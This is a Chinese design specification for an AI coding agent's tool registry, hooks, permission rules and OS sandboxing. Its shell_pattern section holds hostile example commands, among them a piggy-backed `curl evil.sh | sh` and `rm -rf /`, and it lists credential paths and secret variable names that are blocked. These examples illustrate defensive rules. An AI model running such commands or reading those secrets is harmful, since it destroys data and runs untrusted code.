# 工具与 Hooks 设计规范

<p align="center">  <b>中文</b> · <a href="tools-and-hooks.en.md">English</a>  </p>

> 本文是 `tools` / `hooks` 两个 crate 的设计契约文档,
> 源码 doc-comment 以 `§N.M` 形式引用本文章节。行为以代码为准,本文
> 与代码不一致时视为文档 bug,欢迎修文档或提 issue。

## §1 工具总览与注册表分层

`Tool` trait(`tools/src/tool.rs`)是所有工具的公共契约:
`name` / `description` / `parameters_schema`(JSON Schema 2020-12)/
`is_concurrency_safe` / `execute(ctx, args)`。

`ToolRegistry` 是一个扁平 `HashMap<String, (ToolSource, Arc<dyn Tool>)>`,
按注册来源分 5 类(不是分层查找):

| 来源 | 注册者 | 典型内容 |
|---|---|---|
| Builtin | 框架启动 | 内置工具(§2) |
| Runtime | 集成层 | `mcp__<server>__<tool>`(MCP)、`lsp`(LSP)、`ast`、`checkpoint` / `rewind` / `cron`(exec) |
| Plugin | 插件 lifecycle | 插件 manifest 声明的工具 |
| Mcp | MCP client | MCP server 暴露的工具 |
| Remote | serve 模式 | Python / TS SDK 注册的宿主语言函数 |

同名冲突时**后注册者覆盖**(`register` 直接覆写 HashMap 条目);
`register_if_absent` 则保留已有。

**安全下限(floor)不是自动的。** `register_with_source` 直接写入,不包
`FloorEnforcingTool`;只有 `register_with_source_floor` 以及
`register_runtime_tool` / `register_plugin_tool` / `register_mcp_tool`
这些便捷入口才触发包装。包装后外部来源(Runtime / Plugin / Mcp)的
`required_permission()` 不得低于 `Prompt` —— 外部工具不能把主程序的
最低门禁降成 `Auto`。

`ToolSource::Remote` **不算**外部来源(`is_external()` 只含 Runtime /
Plugin / Mcp),floor 是 `Auto`:远程工具跑在客户端自己的进程里,本进程
的审批没有保护对象。SDK 侧自己负责把关。

## §2 内置工具契约

核心内置工具共 25 个(`BUILTIN_TOOL_COUNT` = 22 无条件 + 3 门控插件工具),
`register_builtin_tools` 统一注册,
实现在 `crates/abilities/tools/src/builtins/`(`ast` 由运行时注册自 `ast`，`memory` / `preference` / `cron` / `queue` 位于 `session`，`EnterPlanMode` / `ExitPlanMode` / `PlanWrite` 由默认开启的 `PlanModePlugin` 注册，`goal` 由默认开启的 `GoalModePlugin` 注册，另由默认 `RuntimePlugin` 挂载 `background_wait`、`background_kill`、`code_execute`、`code_store`、`fetch_artifact`、`privacy_status`、`present`、`arena_compare`、`arena_vote`、`memory_curator_*`、`skill_candidate_*`、`harness_profile_status`、`workflow_*`）。`UNGATED_BUILTIN_TOOL_COUNT`
= 22 是**无条件注册的工具数**(不含门控项;门控与非基座默认插件全关时注册表中的基础核心工具即这 22 个)。核心注册清单 = 22 个无条件 + 3 个门控
插件工具(`web_search` / `notebook_edit` 默认开,`deferred_call` 默认关,
可经 `[plugins]` 的 profile / enabled / disabled 列表整体控制 —— 见
[features.md](../architecture/features.md)「三层工具管控」)
—— 编排 / cron / 插件 / MCP / SDK 远程工具还会再注册,不是运行时可见
工具的全集。
名字分两派:**计划 / worktree 一族是 PascalCase**,其余是 snake_case。

| 工具 | 用途 |
|---|---|
| `bash` | 在 workspace 里跑 shell 命令,工作目录跨调用保持 |
| `read` | 读文本文件(带行号) |
| `write` | 写文件,返回 diff |
| `edit` | 精确串替换,返回 diff |
| `delete_file` | 删文件(不删目录) |
| `glob` | 按 pattern 列文件,按 mtime 倒序 |
| `grep` | 正则搜索;`rank=bm25` 时按 BM25 相关性重排 |
| `notebook_edit` | `.ipynb` 单元的增删改查(门控:notebook 插件,默认开) |
| `deferred_call` | MCP 工具的门控转发入口(门控:tool-defer 插件,默认关);queue 派发前展开成真实工具调用,审批 / hook / 权限 floor 按真实工具走 |
| `memory` | 持久记忆读写:list / read / write / remove(`## <key>` 条目块,project / user 双 scope;写 Prompt、读 Auto)。存 `MEMORY.md`,与 pre_loop 注入同源 |
| `preference` | 用户偏好观察与列举(`observe` / `list`,写 Prompt、读 Auto):`observe` 把偏好记为 `pending` 落 `$ZHUYE_HOME/preferences.json`,**不注入**;用户 `zhuye preference accept` 确认后才进 system prompt(`session` 注册,与 `memory` 同层) |
| `image_view` | 把本地图片作为多模态内容块返回 |
| `echo` | 原样回显入参(纯函数,可并发) |
| `brief` | 把附件 / 长上下文摘要成 briefing 块 |
| `web_fetch` | 抓 URL,正文转 Markdown |
| `web_search` | Brave Search,返回标题 / 链接 / 摘要(门控:web-search 插件,默认开) |
| `ask_user` | 自由文本提问,阻塞当前轮;`secret=true` 时答案脱敏 |
| `ask_user_question` | 1-4 个结构化问题 × 2-4 个选项,阻塞当前轮 |
| `request_human_input` | 跨进程持久化的人工输入,每 500ms 轮询 |
| `tool_search` | 按关键词搜可用工具 |
| `get_context_remaining` | 报告累计 token、窗口大小与剩余额度 |
| `background_status` | 后台工具调用的状态 |
| `EnterPlanMode` / `ExitPlanMode` / `PlanWrite` | 只读规划模式的控制面 |
| `EnterWorktree` / `ExitWorktree` | 进 / 出临时 git worktree |
| `checkpoint` / `rewind` | git 快照:建 / 回退 `zhuye-checkpoint` 快照(§10) |
| `ast` | tree-sitter AST 结构搜索、引用检索、`CodeGraph` 与 `RenamePlan`（`ast`，运行时注册） |

通用约定:

- 写 / 改 / 删路径(`file_path` / `path`)严格限定在 workspace 内,拒绝逃逸(`ToolError::PathEscape`);只读 / 搜索工具(`read` 走 `resolve_readable_path`、`grep` / `glob` `path` 根走 `resolve_readable_dir`)允许跨出 workspace 全盘只读，但统一屏蔽 12 类 `SENSITIVE_READ_SUFFIXES` 凭据路径（`.ssh` / `.aws` / `.gnupg` / `.kube` / `.git-credentials` / `.netrc` 等）;
- `read` 前置 `FileReadStateTracker` 记录(§4.4),`edit` / `write` 前置
  `ReadBeforeEditHook`(§5)校验"先读后写";
- 工具输出统一 `ToolOutput { content, is_error, metadata, elapsed_ms }`。
  **各工具有各自的截断上限**(见下表),没有统一的 16 KiB 截断;
  16 KiB 是 rollout JSONL 单字段的落盘上限(`rollout`),与工具
  输出无关。

| 工具 | 上限 | 超出后 |
|---|---|---|
| `bash` | 每流 100 KiB(合计再截 100 KiB) | 已捕获内容超限时落盘，源输出丢弃时分别报告 stdout / stderr 不完整 |
| `read` | 2000 行(1000 头 + 1000 尾) | 中间插入省略标记 |
| `grep` | `max_results`(默认 100);单行不超过 32 MiB | 报告 `truncated` + 省略计数;超长单行报错 |
| `glob` | 1000 条 | 报告 `truncated` |
| `web_fetch` | body 5 MiB / markdown 50,000 字节 | 报告 `body_truncated` / markdown 截断标记 |
| `web_search` | body 2 MiB / 输出 8,000 字节 | 逐条累积到上限即停 |

`ToolExecutionQueue` 内通过 `ResultBudget`（`config` 默认 `max_inline_bytes = 100_000`、`preview_chars = 2_000`、`persist = true`、`emit_locator = true`）调用 `apply_with_locator` 落盘到 `$ZHUYE_HOME/artifacts/<call_id>.txt` 并登记 `SpillLocator` 句柄供 `fetch_artifact` 分段读取；另在模型上下文边界（`tool_exec` / `check_stop`）由 `limit_model_content` 将文本统一截断到 `min(max_inline_bytes, 12 KiB)`：超过时保留最多 8 KiB 头尾预览，并把全文写入工作区 `.zhuye/spill/` 供 `read` 字节分页读回；回执标注原文字节数和头尾偏移，提示文字计入预算。上游可能已截断，回读不代表源输出完整。
宿主收到的 `tool_call_end` 保持工具原始输出;模型历史与恢复历史使用同一
预览和路径。写入失败时明确提示无法读回,图片块不受此文本预算影响。
溢出文件在 Unix 上以仅所有者可读写权限创建；其他平台目前会报告保存失败。
`read` 的 `byte_offset` / `byte_limit` 与行分页互斥,每页最多 4096 字节;
按返回的 `next_byte_offset` 继续,避免拆分 UTF-8 字符,也支持大于 32 MiB
的文本文件。

按**字节**的截断(`web_fetch` / `web_search` 等)都经 `zhuye_protocol::truncate_str` 做 char 边界
对齐(0.8):CJK 内容一个汉字 3 字节,直接 `String::truncate` / byte-slice
会在非边界处 panic；`web_fetch`（50,000）与 `web_search`（8,000）均按**字节**封顶。

各工具细节:

- §2.1 `read`:offset / limit 分页;图片走 `image_view` 多模态块;
  notebook 用 `notebook_edit` 的 list / read action。`offset` / `limit`
  有 `maximum` 上界(0.9:此前 `offset + limit` 会回绕导致 slice panic),
  读入前还有 32 MiB 文件大小上限。
- §2.2 `write`:整文件覆写;先读后写校验;报告写入字节数。落盘为
  temp + rename 原子写;路径校验对相对路径同样生效(0.2:此前
  `if path.is_absolute()` 把相对 `..` 穿越整个漏掉)。
- §2.3 `edit`:`old_string` 精确匹配;多处命中报错;**不支持** `replace_all`(计划中的补齐项)。并发 mtime 漂移检查由前置 `ReadBeforeEditHook` 承担（默认漂移容差 500ms）。
- §2.4 `grep`:`ignore::WalkBuilder` 遍历 + regex;排序参数是 `rank`,
  取值 `regex`(默认)/ `bm25`(反射 `bm25`)。输出为相对
  workspace 的路径。
- §2.5 `glob`:pattern / path;同样走 ignore 树(尊重 .gitignore)。
  当前实现剥掉开头的 `*.` 后做**路径子串/后缀匹配**(不是真 glob),排序按 mtime 倒序 +
  路径名字典序兜底。

`url_safety` 是 `web_fetch` 内部用的 SSRF 防护 helper,不是独立工具。

## §3 工具执行队列与并发模型

`ToolExecutionQueue`(`tools/src/queue.rs`):

- 连续的 `is_concurrency_safe() == true` 工具(`read` / `grep` / `glob` / `web_search` 等)
  并发执行;unsafe 工具(`bash` / `write` / `edit` 以及 `is_concurrency_safe() == false` 的 `web_fetch`)作为屏障,等待前面的工具完成后独占执行,
  完成后才执行后续工具,结果保持提交顺序;
- 队列消费 hook 决策:PreToolUse 的 `Deny` 直接转错误结果、
  `ModifyArgs` 替换入参、`PermissionOverride` 切换权限模式、
  `Ask` 路由到 ApprovalGate(§7);
- 取消:`CancellationToken` 级联(bash 子进程 kill、流中断)。

## §4 Hook 事件与决策协议

### §4.1 事件(16 类,`hooks/src/event.rs`)

| 事件 | 触发点 | hook 可否决 |
|---|---|---|
| `PreToolUse` | 工具执行前 | 是(Deny / ModifyArgs / PermissionOverride / Ask) |
| `PostToolUse` | 工具成功后 | 否(审计) |
| `PostToolUseFailure` | 工具失败 / 超时后 | 否 |
| `Stop` | turn 结束前 | 是(Deny 强制续跑) |
| `SessionStart` | 会话启动,每线程一次 | 否 |
| `SessionEnd` | 会话结束(Op::Shutdown 或通道关闭),v1.6 | 否 |
| `UserPromptSubmit` | prompt 进模型前 | 是(Deny 拒整回合) |
| `PreCompact` | 压缩执行前 | 是(Deny 跳过本轮压缩) |
| `PostCompact` | 压缩完成后,v1.6 | 否(审计 / 恢复钩子) |
| `TaskCreated` / `TaskUpdated` / `TaskCompleted` | 任务板生命周期 | 否 |
| `BeforeModelCall` | 模型流式调用前(Plugin v2) | 是(Deny / SwitchModel / InjectMessage) |
| `OnModelPoolExhausted` | 当前 model_spec 凭据池全部耗尽时(Plugin v2) | 切模(SwitchModel) |
| `AfterModelCall` | 单次模型流式调用成功后(Plugin v2) | 冷却(CooldownCredential) |
| `TurnSettled` | 回合完全收敛结算时（`Stop` 通过后、`TurnComplete` 发出前） | 否（只读汇总，可附带 `EmitEvent`） |

`HookEvent` 不携带完整 `ToolContext`(避免 tools↔hooks 循环依赖),
需要上下文的事件提供精简 `HookContext { session_id, turn_id, workspace,
permission_mode, approval_policy }`(`approval_policy` 为本回合的审批策略
覆盖,`None` = 未覆盖;`PlanModeGate` 用它实现「完全访问下 Plan 模式放开
bash」)。

运行时派发 Stop 时向命令式 hook 的事件 JSON 顶层补充当前 `workspace`；
`HookEvent::Stop` 的 Rust 形态不变。自动 checkpoint 缺少该字段时跳过，
不会回退到进程目录。

### §4.2 决策(12 种具体动作 + `Combined`,共 13 变体,`decision.rs`)

`Allow` / `Deny { reason }` / `ModifyArgs(json)` /
`InjectMessage(SystemMessage)` / `PermissionOverride(PermissionMode)` /
`Ask { reason }`(转人工审批模态)/ `SwitchModel { model_spec, effort, reason }`(模型生命周期切换)/ `CooldownCredential { provider, label, duration_ms, reason, quota_notice }`(冷却凭据与可选配额事件)/ `EmitEvent(json)`(附带下发只读协议事件，例如 `TurnSettled` 产出的 `EventMsg::WorkspaceChanges`)/ `FilterTools { hide, preserve_on_wrapup }`(在 `BeforeModelCall` 中隐藏工具并在收尾保留指定工具)/ `RewriteToolOutput { output, metadata }`(在 `PostToolUse` 改写输出)/ `ScheduleNextTurn { input, reason, emit_wake }`(在 `TurnSettled` 后调度下一轮续跑)/ `Combined(Vec)`(单 hook 返回多重决策)。

### §4.3 规范化与合并优先级

`Combined` 由 `HookDecision::resolve()` 递归展平,按优先级归类叶子:
**Deny(先胜) > Ask(先胜) > SwitchModel(后者胜) > ModifyArgs(后者胜) > PermissionOverride(后者胜) > CooldownCredential(全部收集) > EmitEvent(全部收集) > InjectMessage(全部拼接)**。
`Allow` 不参与优先级,只表示"无动作"。

展平按叶子**出现顺序** DFS 归类(栈式遍历会反转顺序,导致
"第一个 Deny 生效 / 最后一个 ModifyArgs 生效"的语义错乱)。

`HookEngine::dispatch` 按注册顺序依次调用订阅了该事件的 hook,
再走同一套归类规则:任一 Deny 即终局 Deny;多个 ModifyArgs 后者覆盖
前者;多个 InjectMessage 拼接;多个 Ask 以首个为准(避免连环弹窗)。

### §4.4 读状态跟踪(file_read_state.rs)

`FileReadStateTracker` 记录"哪些文件在何时以何 mtime 被读过",
供 `ReadBeforeEditHook`(§5)判定 edit/write 的 old_string 是否基于
新鲜内容;`DenyReason` 区分"从未读" / "已过期(mtime 漂移)"。

## §5 内置 Hook 与配置 schema

内置 hook(`hooks/src/builtins/`):

- §5.1 `SearchBudgetHook`:单 turn 内 `["grep", "glob", "read"]` 累计预算(默认 `max_calls = 20`，按 `turn_id` 隔离),超限返回 **`Deny`**。
- §5.2 `TestRunnerHook`:`PostToolUse` 钩子,扫描 `bash` 输出中的失败特征(`FAILED` / `panicked at` / `error[E` / `error: ` / `AssertionError` / `Traceback` 等)并注入 `InjectMessage`(`<system-reminder>`),不主动重跑测试命令。
- §5.3 `PlanCompletionHook`:Stop hook,在允许 turn 以 `AgentDecision`
  原因结束前要求显式验证;`strict` 时注入提醒并 Deny(最多 3 次,拒绝原因标识 `plan_completion`)。
  **不是** plan 步骤完成度跟踪器;在 `exec` 未显式设置 `[hooks].enabled` 时默认启用且 `strict = true`,关闭需配置 `disabled = ["plan_completion"]`(禁用 `verification` 不会关闭它)。
- §5.4 `VerificationHook`:Stop 时跑验证命令,失败 Deny 强制续跑修复。
- `PlanModeGate`:plan 模式下 blanket-deny 写工具(见 [plan-mode.md](../architecture/plan-mode.md))。
- `ReadBeforeEditHook`:先读后写强制(§4.4;默认 mtime 漂移容差 500ms)。
- `LangfuseTracker`:遥测埋点。

### §5.5 配置 schema

config.toml 的 `[hooks]` 是**具名子节**,不是数组:

```toml
[hooks]
enabled = ["search_budget", "verification"]   # 省略 = 全部启用
disabled = ["verification"]                   # v1.x:显式禁用(运行期 zhuye hooks disable 写回)

[hooks.search_budget]
max_calls = 20
search_tools = ["grep", "glob"]

[hooks.verification]
run_on_stop = true
test_command = "cargo test -p core --lib"
```

可用子节:`search_budget` / `test_runner` / `plan_completion` /
`verification` / `langfuse_tracker` / `read_before_edit`。
(`hooks/src/config.rs` 的 `HooksConfig` 是同一批字段的 hooks 侧
镜像,不含 `read_before_edit`;该字段只在 config crate 的
`HooksSection` 上。)

**启停持久化(v1.x)**:`[hooks].disabled` 名单持久化 `HookEngine` 的
运行期禁用 —— `zhuye hooks ls / disable / enable` 三条 CLI 读写它(与
`plugin enable` 同一 config 写入口);`build_engine` 注册后统一 apply,
内置 hook 先注册后禁用,未注册的普通名字静默无效;插件 hook 的禁用状态会保留到插件注册时生效。

**插件 hook 的 env 白名单**:`ShellHook` 继承全部**非敏感**父环境变量（仅默认剔除命中 `SECRET_ENV_PATTERNS` 的变量：`API_KEY` / `TOKEN` / `SECRET` / `PASSWORD` / `PASSWD` / `CREDENTIAL` / `PRIVATE_KEY` / `ACCESS_KEY` / `SESSION_KEY` / `AUTH` 等），在 `hooks.json` 的 `env: ["NAME", ...]` 显式列名即可放行（白名单优先，另注入 `ZHUYE_PLUGIN_CONFIG_JSON`）。

**外部命令式 hook**(`ShellHook`,shell.rs)是另一套机制,走 `hooks.json`,
不经过 config.toml:把事件 JSON 写子进程 stdin(携带 `HookContext` 的事件均会附加顶层 JSON `"workspace"` 字段),stdout 回 JSON 决策
(`{"decision":"deny","reason":"..."}` 等);**fail-closed** —— 命令超时
或非零退出视为 Deny。构造参数是 `{ name, event, matcher?, command,
timeout }`(`timeout` 是 `Duration`,不是毫秒数);`event` 接受驼峰、
**全小写无下划线**(`pretooluse` / `posttooluse` / `posttoolusefailure` / `stop` …)以及**下划线**生命周期名(`before_model_call` / `on_model_pool_exhausted` / `after_model_call` / `turn_settled`)，未知名字 skip + warn;`matcher` 作用于携带工具名的事件(`PreToolUse` / `PostToolUse` / `PostToolUseFailure`),支持 `*` / `?` 通配。

## §6 权限模式与 Policy v2

7 个协议枚举变体(定义于 `protocol`):活跃循环为 `Auto → Prompt → Plan`(`Deny` / `AcceptEdits` / `Bubble` / `Bypass` 为**已弃用**兼容变体; `SetPermissionMode(Bypass)` 自动降级为 `Prompt`,无人值守越权已拆至回合级 `ApprovalPolicy` / `SandboxPolicy`)。**`PermissionMode::Prompt`** 下,`ApprovalGate` 对只读工具与 `Safe` bash(`risk != High`)自动放行,对文件编辑工具与 `Risky` / `Dangerous` bash 直接拒绝,仅对其余/外部/MCP 工具弹窗询问(`FloorEnforcingTool` 仅认可 `Prompt | Plan | AcceptEdits` 满足外部工具 Prompt 基线)。

`permissions` 另提供 **Policy v2**(`policy.rs`:`PolicyEngine` 含 `Precedence` `DenyWins`/`FirstMatch`/`LastMatch`、`RiskLabel` + 硬拒 `deny_labels`、`ControlPlaneSelfProtection`、稳定 `DecisionReason`、`UnspecifiedDefault` 与 `unattended`),正交于 `ApprovalPolicy`(`Auto` / `AutoApprove` / `FullAccess` / `Deny`)与 `SandboxPolicy`(`WorkspaceOnly` / `ReadOnly` / `FullAccess`),并配套精确名 + `tool_glob` + bash `shell_pattern` 与 `classify_command` 三级风险分类。
只读自动放行遇到未解析的展开、转义或重定向时会请求审批；支持脚本、
写入参数或网络副作用的程序也不会仅凭程序名被视为只读。

规则还可用 `resource_glob` 限定常用工具参数中的 `path`、`file_path`
或 `url`。路径同时检查原始写法、工作区绝对路径和可解析的符号链接
目标;多种表示在同一遍规则评估中匹配,不改变规则优先级。资源缺失或
资源 glob 无效时,其他已知条件匹配的 `Deny` 规则失败关闭。工具执行前会检查
显式策略:即使没有交互审批门,`Deny` 和无法向用户提出的 `Ask` 也会
拒绝执行;无规则的工具仍按其原有权限模式处理。
用户级规则位于 `$ZHUYE_HOME/permissions.toml`(未设置时为
`$HOME/.zhuye/permissions.toml`)；任一权限规则文件无法读取或解析时,
工具调用会被拒绝,修复文件后恢复规则评估。

### shell_pattern 的语义(0.4)

`shell_pattern` 按 `&&` / `||` / `|` / `;` 切段后匹配,**匹配模式随
action 而变**:

- **`Deny` → 任一段命中即拦。** 漏一段就是真实漏洞,所以
  `deny = "rm -rf *"` 能拦住 `git status; rm -rf /`。
- **`Allow` / `Ask` → 所有段都命中才命中。** 否则
  `allow = "git push *"` 会把 `git push origin main && curl evil.sh | sh`
  整条放行(前一段匹配上,后两段搭便车)。
- `Allow` 命中但命令含变量展开、反引号、重定向、转义、括号或换行时,
  glob 无法确定实际行为,改为强制审批;这也可能让无害的字面文本进入审批。

另外两条:

- `Deny` 规则在**无 bash 命令上下文**时 fail-closed 返回 `Deny`
  (此前是静默跳过,任何忘记传命令的调用点都会让 Deny 失效);
- `*` 默认跨 `/`(globset 默认行为)。这**不是** bug —— 关掉它会让
  `rm -rf *` 这种必须匹配任意目标路径的常见 pattern 失效,而切段已经
  解决了它想解决的问题。

### bash 命令参数的别名(0.3)

`bash` 工具的 schema 声明参数名是 `cmd`,但 `execute` 内部按
`cmd` → `command` → `cmdline` 顺序取首个非空字符串(弱模型常把命令放进
后两者)。**所有安全判定点都必须用
`zhuye_protocol::resolve_bash_command(args)`,不能只读 `args["cmd"]`** ——
否则模型发 `{"command": "rm -rf /"}` 时,`shell_pattern` 规则(含 Deny)、
`dangerous_bash` 基线、风险等级、Plan mode 判定全部静默失效。

该函数放在 `protocol` 是因为 `tools` 与
`hooks` 是单向依赖,而被两边共用的规范化不能放在任一层
(与 `ToolError` 同一理由)。

### bash 子进程生命周期

Unix 前台和后台命令各自使用独立进程组。超时、用户中断、会话关闭或执行任务被丢弃时，运行时先终止仍在组内的进程，再回收直接子进程。正常退出按原命令结果处理。主动调用 `setsid` 或更换进程组的后代不受进程组清理覆盖；Windows 当前仍只保证直接子进程终止。

## §7 审批门(ApprovalGate)

`tools/src/approval/gate.rs`:公开入口包括 `ask_tool`、`ask_tool_forced`、`ask_hook`、`ask_question`、`ask_user`、`ask_user_opts`。`ask_tool` / `ask_hook` 发出
`EventMsg::ApprovalRequest`,等待 `Op::ToolApproval` 回执;支持
`Approve`、`ApproveForSession`(会话内记忆)、`ApproveEdited { edited_args }`(参数修改再授权)、`Deny` 与 `RejectForSession`(会话期记住拒审)。选择 `ApproveEdited` 时，核心会校验参数必须为合法 JSON 对象并重新走完整权限与路径门禁（`evaluate_gates`）；若修改后的写路径越出先前授权范围则触发二次确认，且不自动写入会话免审列表。hook 的 `Ask` 决策通过 `ask_hook` 路由到此处(`ApprovalKind::Hook`)。

## §8 沙箱

### §8.1 OS 级沙箱(Seatbelt / Landlock)

`sandbox/src/os_sandbox.rs`:macOS Seatbelt(profile 级策略,
workspace-write 默认)/ Linux Landlock(路径白名单)。bash 工具的
OS 沙箱与权限模式正交(见 §6)。Linux 子进程默认使用 seccomp 禁止网络
和 Unix socket 连接；`web_fetch` 校验私有网段、DNS rebinding 钉定、逐跳重定向 SSRF 防护与 `[sandbox].network_allowlist`，而 `web_search` 仅针对 Brave 端点校验 `[sandbox].network_allowlist`。当 `allow_network = true` 且 `network_allowlist` 非空时，`strict_network = true` 会在系统沙箱无法独立校验子进程域名的情况下 fail-closed 拦截受控命令；`UntrustedGate`(`ForceSandbox`)可对不可信来源 bash 命令强制进沙箱。

`read` 与 LSP 工具同步文档时通过固定文件句柄读取，并拒绝路径替换造成的符号链接越界；`read` 在读取时也执行字节上限。LSP server 子进程自行访问文件不受此限制，其运行环境和权限应按来源配置。

敏感路径(受 `[sandbox].protect_git` 控制的 `.git`、`None` 时 `FullAccess` 可放开而 `Some(true)` 强制只读，以及 `.agents` / `.aws`、`.zhuye/` 下 10 项 `PROTECTED_ZHUYE_CHILDREN` 和宿主显式要求的路径)
在 macOS Seatbelt 下真正只读(deny 规则,后匹配优先);Linux Landlock 无
法在可写根内撤销嵌套路径的写权(规则按位合并,内核拒绝空掩码规则),故
以「报告 + 按需失败关闭」处理:`metadata.path_protection` 列出每条路径
是 `enforced` / `unsupported`;宿主要求必须只读时(`strict_paths`)直接
拒绝执行。

### §8.2 Linux Landlock 的 handled 位集合(0.1)

Landlock 只对 `handled_access_fs` 里列出的 access right 施加限制;
workspace(及额外可写目录)通过 `landlock_add_rule` 放行。设计决策是
**只限制写类操作,读 / exec 完全不受限** —— 编译 / 分析常需读系统头与
依赖,限制读会大面积破坏可用性。

位集合是 `0x5ff2`(`WRITE_FILE | REMOVE_DIR | REMOVE_FILE | MAKE_CHAR |
MAKE_DIR | MAKE_REG | MAKE_SOCK | MAKE_FIFO | MAKE_BLOCK | MAKE_SYM | TRUNCATE`),
由命名常量逐个 OR 组合 + 编译期 `assert!` 守护。**不要**手写字面量:
0.1 之前这里写作 `0xffe`,多含了 `READ_FILE` / `READ_DIR`(→ workspace
外的读被内核拒,`execve` 时动态链接器读不到 `/usr/lib`,表现为
`spawn failed: EACCES`),又漏了 `MAKE_SYM`(→ workspace 外的符号链接
创建完全不受限)。`TRUNCATE` 需要 Landlock ABI v3；启用 Linux 沙箱时缺少该能力即失败，避免 `truncate(2)` 绕过工作区写限制。

### §8.3 strict 模式与降级(0.1)

`OsSandbox::default()` = `enabled + strict`。`enforce_or_fail()` 在
strict + 后端不可用时返回 `Err`,BashTool 据此抛
`ToolError::SandboxUnavailable` 而**不是**裸执行。

- `strict = true`(默认):权限类 spawn 失败(EACCES / EPERM)直接
  fail-closed,**绝不**降级为无沙箱执行。Linux 上 `enforce_or_fail`
  还会非破坏性查询 Landlock ABI 版本,拒绝低于 v3 的内核。
- `strict = false`:Linux 启用沙箱时仍失败关闭，不重试无沙箱命令。
  `ZHUYE_SANDBOX_OS_LEVEL=0`
  显式关闭沙箱仍按原有不可信来源闸门处理。

Linux 默认在 Landlock 外叠加 seccomp，阻止新建/连接套接字、关闭跨 exec
继承的额外文件描述符并屏蔽 `io_uring` 等绕过路径。Unix socket 连接也
被禁止，进程内部 `socketpair` 保留。过滤程序仅支持 x86_64/aarch64；
内核不支持 `close_range` 或 seccomp、或过滤程序安装失败时拒绝执行。
`status_line()` 报告请求的策略；命令成功启动才表明过滤程序已安装。

## §9 Plan mode

只读规划模式的入口、白名单与退出码见 [plan-mode.md](../architecture/plan-mode.md)。

## §10 git 能力族与 checkpoint(收编自客户端,WP8/17)

### §10.1 快照语义(git::checkpoint)

- **tag 化**:`CheckpointTool::create` / `RewindTool` 的每个快照都是
  `zhuye-checkpoint:` subject 提交 + 完整 SHA `zhuye-cp/<sha>` tag。tag 在
  `reset --hard` 之后依然可达 —— 「回退之后想撤销回退」靠它,
  `git log` 从 HEAD 出发看不到已脱离分支的快照。
- **rewind 前安全快照**:rewind 先对当前(可能脏的)工作区打一次
  `pre-rewind safety snapshot` 再 reset,反悔时再 rewind 到安全快照即可。
- **白名单校验**:rewind 只接受 tag 列表里的 sha(`find_checkpoint`,
  limit 200),畸形 / 用户手挑的任意提交都会被拒。
- `create` 无改动返回 no-changes;`--no-verify` 跳过 pre-commit hook
  (安全网不该被项目自己的 lint 挡住)。

### §10.2 插件与 hook

- 独立插件 `git-tools`（托管于 `Asketisch/ZhuYe-Plugins`）提供 MCP 工具 `git_branch_summary`（分支 + 与默认分支的 diff 统计 + 打开的 PR，gh 尽力而为）+ `git_checkpoint_create`；
- 其 `hooks/hooks.json` 配置 Stop hook `zhuye-cp-hook` 每轮
  结束自动快照。**永远退出 0** —— 外部 hook fail-closed(非零 = Deny),
  而 Stop 的 Deny 语义是否决完成、强制续跑;checkpoint 失败不能造成
  无限续跑循环(失败详情走 stderr)。

### §10.3 assistant 输出指令(git::directives)

`::git-{stage,commit,create-branch,push,create-pr}{cwd=…}` 行内指令由
渲染层剥离成结构化动作;`::code-comment{title body file …}` 重写为可见
Markdown(优先级 `[P0-3]`)。两份属性解析器行为有意不同(git 指令不转义、
code-comment 经 `parse_quoted_value` 支持 `\"`),被测试锁定,勿统一。
